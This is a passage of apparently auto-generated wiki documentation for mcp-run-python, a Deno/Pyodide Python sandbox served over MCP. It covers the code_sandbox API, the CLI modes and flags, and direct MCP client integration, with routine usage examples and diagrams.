**Error Types:**
- `'install-error'`: Dependency installation failed
- `'run-error'`: Code execution raised an exception

**Example:**
```python
# Code: print(unknown)
# Result: {'status': 'run-error', 'output': [], 'error': 'NameError: name "unknown" is not defined'}
```

**Sources:** [mcp_run_python/code_sandbox.py:21-24](), [tests/test_sandbox.py:80-96]()

### JsonData Type

The `return_value` field uses the `JsonData` type alias, which represents JSON-serializable data:

```python
JsonData = str | bool | int | float | None | list[JsonData] | dict[str, JsonData]
```

Complex Python objects are automatically converted to JSON-compatible representations. For example, dataclass instances become dictionaries, and numpy arrays become lists.

**Sources:** [mcp_run_python/code_sandbox.py:12](), [tests/test_sandbox.py:60-76]()

## Data Flow

**Execution Flow from User Code to Pyodide:**

```mermaid
sequenceDiagram
    participant App as "User Application"
    participant Sandbox as "code_sandbox()<br/>Lines 53-91"
    participant CS as "CodeSandbox<br/>Lines 27-50"
    participant Session as "ClientSession<br/>mcp.ClientSession"
    participant Tool as "run_python_code<br/>deno/src/main.ts"
    participant Pyodide as "Pyodide Runtime<br/>runPythonAsync"
    
    App->>Sandbox: "async with code_sandbox(...)"
    Sandbox->>Sandbox: "async_prepare_deno_env()<br/>Line 68"
    Sandbox->>Session: "ClientSession(read, write)<br/>Line 87"
    Sandbox-->>App: "yield CodeSandbox(_session)<br/>Line 90"
    
    App->>CS: "eval(code, globals)<br/>Line 31"
    CS->>CS: "Build args dict<br/>Lines 42-44"
    CS->>Session: "call_tool('run_python_code', args)<br/>Line 45"
    Session->>Tool: "execute tool"
    Tool->>Pyodide: "runPythonAsync(code)"
    Pyodide-->>Tool: "stdout, return_value"
    Tool-->>Session: "TextContent(JSON)"
    Session-->>CS: "result.content[0]<br/>Line 46"
    CS->>CS: "json.loads(content_block.text)<br/>Line 48"
    CS-->>App: "RunSuccess | RunError"
    
    App->>Sandbox: "exit context"
    Sandbox->>Session: "close session"
    Sandbox->>Sandbox: "cleanup temp directory"
```

**Sources:** [mcp_run_python/code_sandbox.py:31-50](), [mcp_run_python/code_sandbox.py:68-90]()

## Global Variables

The `globals` parameter allows injecting data into the execution context:

```python
async with code_sandbox() as sandbox:
    result = await sandbox.eval(
        'a + b',
        globals={'a': 4, 'b': 5}
    )
    # result['return_value'] == 9
```

**Object Serialization:**

Complex Python objects are serialized to JSON before being passed to the sandbox. The serialization rules:

| Python Type | Serialized As | Example |
|-------------|---------------|---------|
| Primitives (`int`, `str`, `bool`, `float`, `None`) | Direct pass-through | `42` → `42` |
| Lists | JSON arrays | `[1, 2, 3]` → `[1, 2, 3]` |
| Dicts | JSON objects | `{'a': 1}` → `{"a": 1}` |
| Dataclasses | Dicts with field names as keys | `Foobar(1, '2', b'3')` → `{"a": 1, "b": "2", "c": "3"}` |
| Bytes | Base64-encoded strings | `b'abc'` → `"abc"` (UTF-8 if possible) |

**Sources:** [tests/test_sandbox.py:44-77]()

## Log Handler

The `log_handler` callback receives log messages during both dependency installation and code execution:

```python
def log_handler(level: str, message: str):
    print(f'{level}: {message}')

async with code_sandbox(log_handler=log_handler) as sandbox:
    # Logs dependency installation progress
    result = await sandbox.eval('print("hello")')
    # Logs stdout: info: hello
```

**Log Levels:**

| Level | Source | Example Message |
|-------|--------|-----------------|
| `'debug'` | Dependency installation | `"Loading numpy, pandas"` |
| `'info'` | Code stdout output | `"hello 123"` |
| `'warning'` | Warning messages | Dependency conflicts |
| `'error'` | Error messages | Installation failures |

When `log_handler` is provided, the sandbox automatically sets the logging level to `'debug'` to capture all messages.

**Sources:** [mcp_run_python/code_sandbox.py:77-89](), [tests/test_sandbox.py:195-211](), [examples/sandbox.py:7-8]()

## Multiple Executions

A single `CodeSandbox` instance can execute multiple code snippets sequentially:

```python
async with code_sandbox() as sandbox:
    result1 = await sandbox.eval('x = 1\nx')  # Sets x to 1
    result2 = await sandbox.eval('x + 1')     # Accesses x from previous execution
    result3 = await sandbox.eval('x = 5\nx')  # Updates x to 5
```

**Important:** Each `eval()` call maintains state from previous executions within the same sandbox. Variables, imports, and function definitions persist across calls.

**Sources:** [tests/test_sandbox.py:157-164]()

## Concurrent Sandboxes

Multiple `CodeSandbox` instances can run concurrently, each with isolated state and dependencies:

```python
async with code_sandbox(dependencies=['numpy']) as sandbox_a:
    async with code_sandbox(dependencies=['requests']) as sandbox_b:
        # These run in parallel with isolated dependencies
        result_a = await sandbox_a.eval('import numpy\nnumpy.array([1, 2, 3])')
        result_b = await sandbox_b.eval('import requests\nrequests.__version__')
```

Each sandbox:
- Runs in a separate Deno subprocess
- Has its own Pyodide environment
- Has an isolated set of installed dependencies
- Cannot access state from other sandboxes

**Sources:** [tests/test_sandbox.py:167-192]()

## Implementation Architecture

**Code Entity Relationships:**

```mermaid
graph TB
    subgraph "mcp_run_python/code_sandbox.py"
        CodeSandboxFunc["code_sandbox()<br/>Lines 53-91<br/>@asynccontextmanager"]
        CodeSandboxClass["CodeSandbox<br/>Lines 27-50<br/>@dataclass"]
        EvalMethod["CodeSandbox.eval()<br/>Lines 31-50<br/>async method"]
        Types["RunSuccess: Lines 15-18<br/>RunError: Lines 21-24<br/>JsonData: Line 12"]
    end
    
    subgraph "mcp_run_python/main.py"
        PrepDeno["async_prepare_deno_env()<br/>Returns DenoEnv"]
        LogHandler["LogHandler<br/>Callable type"]
    end
    
    subgraph "mcp Package"
        StdioClient["stdio_client()<br/>from mcp.client.stdio"]
        ClientSession["ClientSession<br/>from mcp"]
        StdioServerParams["StdioServerParameters<br/>Line 75"]
    end
    
    subgraph "Deno Runtime (deno/src)"
        MCPServer["main.ts<br/>McpServer instance"]
        RunCode["runCode.ts<br/>run() function"]
    end
    
    CodeSandboxFunc --> |"calls"| PrepDeno
    CodeSandboxFunc --> |"uses"| StdioClient
    CodeSandboxFunc --> |"creates"| ClientSession
    CodeSandboxFunc --> |"yields"| CodeSandboxClass
    CodeSandboxFunc --> |"accepts"| LogHandler
    
    CodeSandboxClass --> |"stores"| ClientSession
    EvalMethod --> |"calls"| ClientSession
    EvalMethod --> |"returns"| Types
    
    PrepDeno --> |"spawns"| MCPServer
    StdioClient --> |"connects to"| MCPServer
    ClientSession --> |"invokes"| RunCode
```

**Initialization Phases:**

The `code_sandbox()` function at [mcp_run_python/code_sandbox.py:53-91]() orchestrates initialization in distinct phases:

| Phase | Lines | Component | Action |
|-------|-------|-----------|--------|
| 1. Environment | 68-74 | `async_prepare_deno_env()` | Creates temp directory, installs dependencies, returns `DenoEnv` |
| 2. Transport | 75-76 | `StdioServerParameters` | Configures command, args, and cwd for Deno subprocess |
| 3. Logging | 77-84 | `logging_callback_()` | Wraps user's `log_handler` in MCP notification format |
| 4. Session | 86-87 | `stdio_client()` | Opens stdio pipes to Deno subprocess |
| 5. Protocol | 87-90 | `ClientSession()` | Establishes MCP protocol connection with logging |
| 6. Execution | 90 | `CodeSandbox(_session)` | Yields API wrapper for user code |

**Sources:** [mcp_run_python/code_sandbox.py:1-91](), [mcp_run_python/main.py]()

## Networking Control

The `allow_networking` parameter controls network access during code execution:

```python
async with code_sandbox(dependencies=['httpx'], allow_networking=False) as sandbox:
    result = await sandbox.eval('''
        import httpx
        async with httpx.AsyncClient() as client:
            await client.get('http://example.com')
    ''')
    # Result will be a RunError with "Requires net access" error
```

When `allow_networking=False`:
- Network operations raise `ConnectError` or similar exceptions
- Dependency installation still works (separate phase)
- Provides isolation for untrusted code execution

See [Networking Control](#6.2) for security implications.

**Sources:** [tests/test_sandbox.py:213-226](), [mcp_run_python/code_sandbox.py:58]()

## Error Handling

The `eval()` method never raises exceptions for code execution failures. All errors are returned as `RunError` dictionaries:

| Error Scenario | Status | Error Content |
|----------------|--------|---------------|
| Syntax error | `'run-error'` | Full traceback with syntax error details |
| Runtime exception | `'run-error'` | Full traceback with file/line context |
| Name error | `'run-error'` | NameError traceback |
| Dependency install failure | `'install-error'` | micropip error message |

**Example Error Response:**
```python
{
    'status': 'run-error',
    'output': [],
    'error': '''Traceback (most recent call last):
  File "main.py", line 1, in <module>
    print(unknown)
          ^^^^^^^
NameError: name 'unknown' is not defined
'''
}
```

**Sources:** [tests/test_sandbox.py:80-133]()

## Performance Considerations

**Sandbox Creation Overhead:**
- First sandbox creation: ~2-3 seconds (Deno + dependency installation)
- Subsequent sandboxes with cached dependencies: ~1-2 seconds
- Sandbox reuse is more efficient than creating new sandboxes

**Concurrent Execution:**
Multiple `eval()` calls on the same sandbox execute sequentially (not in parallel). For parallel execution, create multiple sandbox instances:

```python
async with code_sandbox() as sandbox:
    # Sequential execution
    results = await asyncio.gather(*[sandbox.eval(code) for _ in range(10)])
```

**Sources:** [examples/sandbox.py:30-33]()

## Type Definitions Summary

```mermaid
classDiagram
    class CodeSandbox {
        -_session: ClientSession
        +eval(code: str, globals: dict | None) RunSuccess | RunError
    }
    
    class RunSuccess {
        +status: 'success'
        +output: list[str]
        +return_value: JsonData
    }
    
    class RunError {
        +status: 'install-error' | 'run-error'
        +output: list[str]
        +error: str
    }
    
    class JsonData {
        <<TypeAlias>>
        str | bool | int | float | None | list | dict
    }
    
    CodeSandbox --> RunSuccess : returns
    CodeSandbox --> RunError : returns
    RunSuccess --> JsonData : contains
```

**Sources:** [mcp_run_python/code_sandbox.py:12-29]()

---

# Page: CLI Usage

# CLI Usage

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [README.md](README.md)
- [mcp_run_python/_cli.py](mcp_run_python/_cli.py)
- [tests/test_cli.py](tests/test_cli.py)

</details>



This page documents the command-line interface (CLI) for `mcp-run-python`, which provides direct access to the MCP server through various transport modes. The CLI is the primary way to run `mcp-run-python` as a standalone server or subprocess.

For programmatic usage through Python code, see [Code Sandbox API](#4.1). For direct MCP client connections, see [Direct MCP Client Integration](#4.3). For integration with AI frameworks, see [Pydantic AI Integration](#4.4).

## Overview

The CLI is implemented in [`mcp_run_python/_cli.py`](mcp_run_python/_cli.py:1-73)() and serves as a wrapper around the `run_mcp_server` function from [`main.py`](). It handles argument parsing, dependency specification, and server mode selection. The CLI can be invoked using `uvx` without requiring explicit installation, making it suitable for rapid deployment and testing scenarios.

**Sources:** [mcp_run_python/_cli.py:1-73](), [README.md:55-73]()

## Command Syntax

```bash
uvx mcp-run-python [OPTIONS] MODE
```

Where `MODE` is one of: `stdio`, `streamable-http`, `streamable-http-stateless`, or `example`.

**Sources:** [README.md:57-59](), [mcp_run_python/_cli.py:31-36]()

## Command-Line Arguments

The CLI accepts the following arguments, as defined in [`_cli.py:18-36`](mcp_run_python/_cli.py:18-36)():

| Argument | Type | Description | Default |
|----------|------|-------------|---------|
| `mode` | Positional | Server mode: `stdio`, `streamable-http`, `streamable-http-stateless`, or `example` | Required |
| `--port` | Integer | Port for HTTP modes | 3001 |
| `--deps`, `--dependencies` | String | Comma-separated list of Python packages to install | None |
| `--disable-networking` | Flag | Disable network access during Python code execution | False (networking enabled) |
| `--verbose` | Flag | Enable debug-level logging to stderr | False (info-level) |
| `--version` | Flag | Display version and exit | - |

### Argument Processing Flow

```mermaid
graph TB
    CLI["cli() entry point<br/>[_cli.py:12]"]
    CLILogic["cli_logic(args_list)<br/>[_cli.py:16]"]
    Parser["argparse.ArgumentParser<br/>[_cli.py:18-36]"]
    Version["Version check<br/>[_cli.py:39-41]"]
    Mode["Mode validation<br/>[_cli.py:42-58]"]
    Logging["logging.basicConfig<br/>[_cli.py:43-47]"]
    DepsParser["Parse deps string<br/>[_cli.py:49]"]
    RunServer["run_mcp_server()<br/>[main.py]"]
    Exit["Return exit code<br/>[_cli.py:58]"]
    
    CLI --> CLILogic
    CLILogic --> Parser
    Parser --> Version
    Version -->|"--version"| Exit
    Version -->|"mode present"| Mode
    Mode -->|"no mode"| Exit
    Mode --> Logging
    Logging --> DepsParser
    DepsParser --> RunServer
    RunServer --> Exit
```

**Sources:** [mcp_run_python/_cli.py:12-61]()

## Server Modes

### stdio Mode

The `stdio` mode runs the MCP server with the [Stdio transport](https://modelcontextprotocol.io/specification/2025-06-18/basic/transports#stdio), communicating through standard input and output. This is the recommended mode for local subprocess execution.

**Use Cases:**
- Running as a subprocess from Python applications (see [Pydantic AI Integration](#4.4))
- Local integration with MCP clients
- Development and testing

**Example:**
```bash
uvx mcp-run-python stdio
```

**Sources:** [README.md:63-65](), [mcp_run_python/_cli.py:33]()

### streamable-http Mode

The `streamable-http` mode runs the MCP server with the [Streamable HTTP transport](https://modelcontextprotocol.io/specification/2025-06-18/basic/transports#streamable-http) in stateful mode. This supports server-to-client notifications and maintains session state.

**Use Cases:**
- Remote server deployment
- Applications requiring server-initiated notifications
- Stateful multi-request sessions

**Example:**
```bash
uvx mcp-run-python --port 8080 streamable-http
```

**Transport Details:** See [Communication Transports](#5.4) for HTTP transport architecture.

**Sources:** [README.md:66-69](), [mcp_run_python/_cli.py:33]()

### streamable-http-stateless Mode

The `streamable-http-stateless` mode runs the MCP server with the Streamable HTTP transport in stateless mode. Server-to-client notifications are not supported in this mode.

**Use Cases:**
- Stateless HTTP APIs
- Load-balanced deployments
- Simple request/response patterns without session requirements

**Example:**
```bash
uvx mcp-run-python --port 8080 streamable-http-stateless
```

**Sources:** [README.md:70-71](), [mcp_run_python/_cli.py:33]()

### example Mode

The `example` mode executes a minimal test script that uses `numpy` to verify the installation and basic functionality. This mode exits after running the example code.

**Use Cases:**
- Installation verification
- Basic functionality testing
- Debugging environment setup

**Example:**
```bash
uvx mcp-run-python --deps numpy example
```

**Note:** The example mode requires the `numpy` dependency to be specified via `--deps`, as shown in the test suite at [`tests/test_cli.py:14-19`](tests/test_cli.py:14-19)().

**Sources:** [README.md:72-73](), [tests/test_cli.py:14-19]()

## Mode Selection Flow

```mermaid
graph LR
    Input["CLI invocation"]
    Parse["Argument parsing<br/>[_cli.py:38]"]
    VersionCheck{"--version?"}
    ModeCheck{"mode present?"}
    ModeValue{"mode value"}
    
    Stdio["stdio mode<br/>StdioServerTransport"]
    HTTP["streamable-http mode<br/>HTTP stateful"]
    HTTPStateless["streamable-http-stateless mode<br/>HTTP stateless"]
    Example["example mode<br/>Test execution"]
    
    RunServer["run_mcp_server(mode)<br/>[_cli.py:50-57]"]
    Error["parser.error('Mode is required')<br/>[_cli.py:60]"]
    
    Input --> Parse
    Parse --> VersionCheck
    VersionCheck -->|Yes| Output["Print version & exit"]
    VersionCheck -->|No| ModeCheck
    ModeCheck -->|No| Error
    ModeCheck -->|Yes| ModeValue
    
    ModeValue -->|"stdio"| Stdio
    ModeValue -->|"streamable-http"| HTTP
    ModeValue -->|"streamable-http-stateless"| HTTPStateless
    ModeValue -->|"example"| Example
    
    Stdio --> RunServer
    HTTP --> RunServer
    HTTPStateless --> RunServer
    Example --> RunServer
    
    RunServer --> Exit["Return exit code"]
```

**Sources:** [mcp_run_python/_cli.py:38-61]()

## Dependency Installation

Dependencies are specified as a comma-separated string via the `--deps` argument. The CLI parses this string and passes it to `run_mcp_server` as a list, as shown in [`_cli.py:49-54`](mcp_run_python/_cli.py:49-54)().

**Parsing Logic:**
```python
deps: list[str] = args.deps.split(',') if args.deps else []
```

**Example:**
```bash
uvx mcp-run-python --deps numpy,pandas,matplotlib stdio
```

The dependency installation process uses a two-phase security model documented in [Dependency Management](#6.2) and [Dependency Installation Security](#7.4).

**Sources:** [mcp_run_python/_cli.py:25](), [mcp_run_python/_cli.py:49]()

## Logging Configuration

The CLI configures Python's logging module to output to stderr with configurable verbosity, as implemented in [`_cli.py:43-47`](mcp_run_python/_cli.py:43-47)():

```python
logging.basicConfig(
    level=logging.DEBUG if args.verbose else logging.INFO,
    stream=sys.stderr,
    format='%(message)s',
)
```

### Logging Levels

| Flag | Level | Output |
|------|-------|--------|
| Default | `INFO` | Standard operational messages |
| `--verbose` | `DEBUG` | Detailed debugging information including dependency installation steps |

### Dependency Installation Logging

The CLI provides a custom log handler for dependency installation messages via the `deps_log_handler` function at [`_cli.py:66-72`](mcp_run_python/_cli.py:66-72)(). This handler prefixes installation messages with `"install: "` to distinguish them from runtime logs.

**Sources:** [mcp_run_python/_cli.py:43-47](), [mcp_run_python/_cli.py:63-72]()

## Network Access Control

By default, Python code executed by the server has network access enabled. The `--disable-networking` flag inverts this behavior by setting the `allow_networking` parameter to `False` when calling `run_mcp_server`, as shown in [`_cli.py:52`](mcp_run_python/_cli.py:52)().

**Security Implications:** See [Network Access Control](#7.3) for details on Deno's permission system.

**Example:**
```bash
uvx mcp-run-python --disable-networking stdio
```

**Sources:** [mcp_run_python/_cli.py:27-28](), [mcp_run_python/_cli.py:52]()

## Exit Codes

The CLI returns integer exit codes based on execution results:

| Exit Code | Meaning | Source |
|-----------|---------|--------|
| `0` | Success | Version display or successful execution |
| `1` | Error | Failed execution or missing dependencies |
| Non-zero | Propagated from `run_mcp_server` | Execution errors |

The exit code is determined by the return value from `run_mcp_server`, as shown in [`_cli.py:50-58`](mcp_run_python/_cli.py:50-58)().

**Test Coverage:** See [`tests/test_cli.py:8-19`](tests/test_cli.py:8-19)() for exit code test cases.

**Sources:** [mcp_run_python/_cli.py:50-58](), [tests/test_cli.py:8-19]()

## CLI to Server Integration

```mermaid
graph TB
    subgraph "CLI Layer [_cli.py]"
        Entry["cli()<br/>[_cli.py:12]"]
        Logic["cli_logic(args_list)<br/>[_cli.py:16]"]
        ArgParse["ArgumentParser<br/>[_cli.py:18-36]"]
        DepsHandler["deps_log_handler<br/>[_cli.py:66-72]"]
    end
    
    subgraph "Main Module [main.py]"
        RunServer["run_mcp_server(mode, ...)<br/>[main.py]"]
        PrepEnv["async_prepare_deno_env(mode, deps)<br/>[main.py]"]
    end
    
    subgraph "Deno Process"
        DenoMain["main.ts"]
        ServerMode{"mode"}
        StdioTransport["StdioServerTransport"]
        HTTPTransport["HTTPServerTransport"]
    end
    
    Entry --> Logic
    Logic --> ArgParse
    ArgParse --> Logic
    Logic --> RunServer
    Logic --> DepsHandler
    DepsHandler -.logs to.-> RunServer
    
    RunServer --> PrepEnv
    PrepEnv -.spawns.-> DenoMain
    
    RunServer -.spawns.-> DenoMain
    DenoMain --> ServerMode
    ServerMode -->|"stdio"| StdioTransport
    ServerMode -->|"streamable_http"| HTTPTransport
    ServerMode -->|"streamable_http_stateless"| HTTPTransport
```

**Sources:** [mcp_run_python/_cli.py:1-73](), [README.md:55-73]()

## Common Usage Patterns

### Local Development with Dependencies

```bash
uvx mcp-run-python --deps numpy,pandas --verbose stdio
```

This command:
1. Installs `numpy` and `pandas` in a temporary Deno environment
2. Runs the server in stdio mode
3. Outputs debug-level logs to stderr

### Remote HTTP Server

```bash
uvx mcp-run-python --port 8080 --deps requests streamable-http
```

This command:
1. Installs the `requests` package
2. Starts an HTTP server on port 8080
3. Supports stateful sessions with server-to-client notifications

### Secure Execution Without Network

```bash
uvx mcp-run-python --disable-networking stdio
```

This command runs the server without network access for maximum security isolation.

### Installation Verification

```bash
uvx mcp-run-python --deps numpy example
```

This command verifies that the package is correctly installed and can execute Python code with dependencies.

**Sources:** [README.md:55-73](), [tests/test_cli.py:14-19]()

## Integration with Other Components

The CLI serves as the entry point for several integration patterns:

- **Subprocess Execution:** The CLI is spawned as a subprocess by [Pydantic AI Integration](#4.4) via `MCPServerStdio`
- **Direct Invocation:** Users can run the CLI directly for standalone server deployment
- **Testing:** The CLI is used in the test suite to verify end-to-end functionality

For programmatic control without CLI overhead, use [Code Sandbox API](#4.1) or [Direct MCP Client Integration](#4.3).

**Sources:** [README.md:75-103](), [mcp_run_python/_cli.py:1-73]()

---

# Page: Direct MCP Client Integration

# Direct MCP Client Integration

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [examples/direct.py](examples/direct.py)
- [mcp_run_python/main.py](mcp_run_python/main.py)
- [tests/test_mcp_servers.py](tests/test_mcp_servers.py)

</details>



## Purpose and Scope

This page describes how to use `async_prepare_deno_env` to obtain direct control over the Deno environment and integrate it with MCP client libraries. This pattern provides lower-level access than the `code_sandbox` API (see [Code Sandbox API](#3.1)), allowing you to manage the MCP session and tool invocations yourself.

For higher-level Python code execution, see [Code Sandbox API](#3.1). For using mcp-run-python with Pydantic AI agents, see [Pydantic AI Integration](#3.4). For command-line usage, see [CLI Usage](#3.2).

---

## Overview

The direct MCP client integration pattern involves two phases:

1. **Environment Preparation**: Call `async_prepare_deno_env` to prepare a temporary Deno environment with dependencies installed
2. **MCP Client Connection**: Use the returned `DenoEnv` to spawn a Deno subprocess and establish an MCP client session

This approach gives you full control over the MCP protocol interaction, allowing you to:
- Manage tool discovery and invocation manually
- Handle multiple tool calls in a single session
- Integrate with any MCP client library
- Control session lifecycle independently

```mermaid
graph TD
    User["User Code"]
    PrepEnv["async_prepare_deno_env()"]
    DenoEnv["DenoEnv Object"]
    MCPClient["MCP Client Library"]
    DenoProcess["Deno Subprocess"]
    MCPServer["MCP Server<br/>(main.ts)"]
    
    User -->|"call with dependencies"| PrepEnv
    PrepEnv -->|"installs deps, returns"| DenoEnv
    User -->|"uses cwd, args"| DenoEnv
    DenoEnv -->|"spawn subprocess"| MCPClient
    MCPClient -->|"stdio transport"| DenoProcess
    DenoProcess -->|"runs"| MCPServer
    MCPClient -->|"call_tool()"| MCPServer
    MCPServer -->|"results"| MCPClient
    MCPClient -->|"returns"| User
```

**Sources**: [mcp_run_python/main.py:131-154](), [examples/direct.py:1-34]()

---

## The async_prepare_deno_env Function

The `async_prepare_deno_env` function is the entry point for direct integration. It is an async context manager that prepares a temporary Deno environment.

### Function Signature

```python
async def async_prepare_deno_env(
    mode: Mode,
    *,
    http_port: int | None = None,
    dependencies: list[str] | None = None,
    return_mode: Literal['json', 'xml'] = 'xml',
    deps_log_handler: LogHandler | None = None,
    allow_networking: bool = True,
) -> AsyncIterator[DenoEnv]
```

### Parameters

| Parameter | Type | Default | Description |
|-----------|------|---------|-------------|
| `mode` | `Literal['stdio', 'streamable_http', 'example']` | Required | Transport mode for the MCP server |
| `http_port` | `int \| None` | `None` | Port for HTTP mode (only valid with `streamable_http`) |
| `dependencies` | `list[str] \| None` | `None` | Python packages to install via micropip |
| `return_mode` | `Literal['json', 'xml']` | `'xml'` | Format for tool result output |
| `deps_log_handler` | `LogHandler \| None` | `None` | Callback for dependency installation logs |
| `allow_networking` | `bool` | `True` | Whether to allow network access during code execution |

### Environment Preparation Process

```mermaid
sequenceDiagram
    participant Code as "User Code"
    participant APE as "async_prepare_deno_env"
    participant TempDir as "Temporary Directory"
    participant Deno as "Deno (install phase)"
    participant DenoEnv as "DenoEnv"
    
    Code->>APE: "async with async_prepare_deno_env(...)"
    APE->>TempDir: "Create temp dir"
    APE->>TempDir: "Copy deno files from package"
    APE->>Deno: "deno run --allow-write (install deps)"
    Deno-->>APE: "Dependencies installed"
    APE->>DenoEnv: "Create with cwd and args"
    APE-->>Code: "Yield DenoEnv"
    Note over Code: User spawns Deno subprocess<br/>and connects MCP client
    Code->>APE: "Exit context manager"
    APE->>TempDir: "Delete temp directory"
```

**Sources**: [mcp_run_python/main.py:131-154](), [mcp_run_python/main.py:96-128]()

---

## The DenoEnv Object

The `DenoEnv` dataclass contains the information needed to spawn the Deno subprocess:

```python
@dataclass
class DenoEnv:
    cwd: Path
    args: list[str]
```

### Fields

| Field | Type | Description |
|-------|------|-------------|
| `cwd` | `Path` | Working directory containing the Deno project with installed dependencies |
| `args` | `list[str]` | Command-line arguments to pass to the `deno` command |

### Usage Pattern

The `DenoEnv` object is designed to be used with subprocess spawning or MCP client libraries that need to start a server process:

```python
async with async_prepare_deno_env('stdio', dependencies=['numpy']) as deno_env:
    # Use deno_env.cwd as the working directory
    # Use deno_env.args as arguments to 'deno' command
    server_params = StdioServerParameters(
        command='deno',
        args=deno_env.args,
        cwd=deno_env.cwd
    )
```

**Sources**: [mcp_run_python/main.py:62-65](), [examples/direct.py:15-16]()

---

## Complete Integration Example

The following diagram shows how the components interact in a complete example:

```mermaid
graph LR
    subgraph "User Code (examples/direct.py)"
        Main["main() function"]
        PrepCall["async_prepare_deno_env()"]
        StdioClient["stdio_client()"]
        Session["ClientSession"]
    end
    
    subgraph "mcp_run_python Package"
        AsyncPrepEnv["async_prepare_deno_env<br/>(main.py:131-154)"]
        DenoEnvObj["DenoEnv<br/>(main.py:62-65)"]
    end
    
    subgraph "MCP Client Library"
        StdioParams["StdioServerParameters"]
        ClientLib["stdio_client transport"]
        SessionMgr["ClientSession manager"]
    end
    
    subgraph "Deno Subprocess"
        DenoProc["deno process"]
        MCPSrv["MCP Server (main.ts)"]
        RunTool["run_python_code tool"]
    end
    
    Main --> PrepCall
    PrepCall --> AsyncPrepEnv
    AsyncPrepEnv --> DenoEnvObj
    DenoEnvObj --> StdioParams
    StdioParams --> ClientLib
    ClientLib --> DenoProc
    DenoProc --> MCPSrv
    Main --> StdioClient
    StdioClient --> Session
    Session --> MCPSrv
    MCPSrv --> RunTool
```

### Example Code Walkthrough

The following example from [examples/direct.py:1-34]() demonstrates the complete integration:

#### Step 1: Prepare Environment

```python
async with async_prepare_deno_env('stdio', dependencies=['numpy']) as deno_env:
```

This creates a temporary Deno environment with numpy installed and yields a `DenoEnv` object.

#### Step 2: Create Server Parameters

```python
server_params = StdioServerParameters(
    command='deno',
    args=deno_env.args,
    cwd=deno_env.cwd
)
```

The `StdioServerParameters` from the MCP client library specifies how to spawn the server subprocess.

#### Step 3: Establish Client Connection

```python
async with stdio_client(server_params) as (read, write):
    async with ClientSession(read, write) as session:
```

The `stdio_client` establishes stdio-based transport, and `ClientSession` manages the MCP protocol session.

#### Step 4: Initialize and Discover Tools

```python
await session.initialize()
tools = await session.list_tools()
```

Initialize the session and query available tools (will return the `run_python_code` tool).

#### Step 5: Call Tools

```python
result = await session.call_tool('run_python_code', {'python_code': code})
content_block = result.content[0]
print(content_block.text)
```

Invoke the tool with Python code and process the results.

**Sources**: [examples/direct.py:1-34]()

---

## Lifecycle Management

The `async_prepare_deno_env` context manager handles the complete lifecycle of the Deno environment:

```mermaid
stateDiagram-v2
    [*] --> Entering: async with async_prepare_deno_env(...)
    Entering --> CreatingTemp: Create temporary directory
    CreatingTemp --> CopyingFiles: Copy deno source files
    CopyingFiles --> InstallingDeps: Run deno with --allow-write
    InstallingDeps --> YieldingEnv: Yield DenoEnv object
    YieldingEnv --> UserCode: User code executes
    UserCode --> Exiting: Context manager exit
    Exiting --> Cleanup: Delete temporary directory
    Cleanup --> [*]
    
    note right of InstallingDeps
        Dependencies installed to
        node_modules/ with write
        permissions enabled
    end note
    
    note right of UserCode
        User spawns Deno subprocess
        with read-only permissions
        and manages MCP session
    end note
```

### Two-Phase Security Model

The lifecycle implements a two-phase security model:

1. **Installation Phase** ([mcp_run_python/main.py:103-116]()): Deno runs with `--allow-write=./node_modules` to install dependencies
2. **Execution Phase** ([mcp_run_python/main.py:118-125]()): Deno runs with read-only permissions (`--allow-read=./node_modules`)

This ensures that user-provided Python code cannot modify the filesystem after dependencies are installed.

**Sources**: [mcp_run_python/main.py:131-154](), [mcp_run_python/main.py:157-197]()

---

## Configuration Options

### Mode Selection

The `mode` parameter determines the MCP transport:

| Mode | Use Case | Transport |
|------|----------|-----------|
| `'stdio'` | Local subprocess | Standard input/output pipes |
| `'streamable_http'` | Remote HTTP server | HTTP with streaming responses |
| `'example'` | Testing | Runs demo code |

**Sources**: [mcp_run_python/main.py:16-17]()

### Dependency Installation

Dependencies are specified as a list of package names compatible with micropip:

```python
dependencies=['numpy', 'pandas', 'requests']
```

These packages are installed during the environment preparation phase. The installation process emits log messages that can be captured via `deps_log_handler`:

```python
def log_handler(level: LoggingLevel, msg: str):
    print(f"[{level}] {msg}")

async with async_prepare_deno_env(
    'stdio',
    dependencies=['numpy'],
    deps_log_handler=log_handler
) as deno_env:
    ...
```

**Sources**: [mcp_run_python/main.py:101-116]()

### Return Mode

The `return_mode` parameter controls the format of tool results:

| Mode | Format | Description |
|------|--------|-------------|
| `'xml'` | XML tags | Results wrapped in `<stdout>`, `<stderr>`, `<result>` tags |
| `'json'` | JSON object | Results as JSON with `stdout`, `stderr`, `result` keys |

**Sources**: [mcp_run_python/main.py:26](), [mcp_run_python/main.py:74](), [mcp_run_python/main.py:188]()

### Network Access Control

The `allow_networking` parameter controls whether executed Python code can make network requests:

```python
async with async_prepare_deno_env(
    'stdio',
    allow_networking=False  # Disable network access
) as deno_env:
    ...
```

Note that networking is always enabled during dependency installation, regardless of this setting. This parameter only affects the execution phase.

**Sources**: [mcp_run_python/main.py:28](), [mcp_run_python/main.py:76](), [mcp_run_python/main.py:178-182]()

---

## Comparison to Other Usage Patterns

### vs. Code Sandbox API

| Aspect | Direct Integration | Code Sandbox API ([#3.1](#3.1)) |
|--------|-------------------|----------------------------------|
| Control Level | Low-level, manual session management | High-level, automatic session |
| MCP Protocol | Explicit tool calls | Hidden behind `eval()` |
| Session Management | User-controlled | Managed by context manager |
| Multiple Executions | Manual tool calls | Call `eval()` multiple times |
| Use Case | Custom MCP workflows | Simple code execution |

```mermaid
graph TB
    subgraph "Direct Integration Path"
        D1["async_prepare_deno_env()"]
        D2["DenoEnv"]
        D3["MCP Client Library"]
        D4["session.call_tool()"]
        D5["Manual result parsing"]
    end
    
    subgraph "Code Sandbox Path"
        C1["code_sandbox()"]
        C2["CodeSandbox object"]
        C3["sandbox.eval()"]
        C4["Automatic parsing"]
    end
    
    D1 --> D2
    D2 --> D3
    D3 --> D4
    D4 --> D5
    
    C1 --> C2
    C2 --> C3
    C3 --> C4
    
    Note1["User manages<br/>MCP protocol"]
    Note2["Abstraction<br/>handles MCP"]
    
    D4 -.-> Note1
    C3 -.-> Note2
```

**Sources**: [mcp_run_python/main.py:131-154](), [examples/direct.py:1-34]()

### vs. Pydantic AI Integration

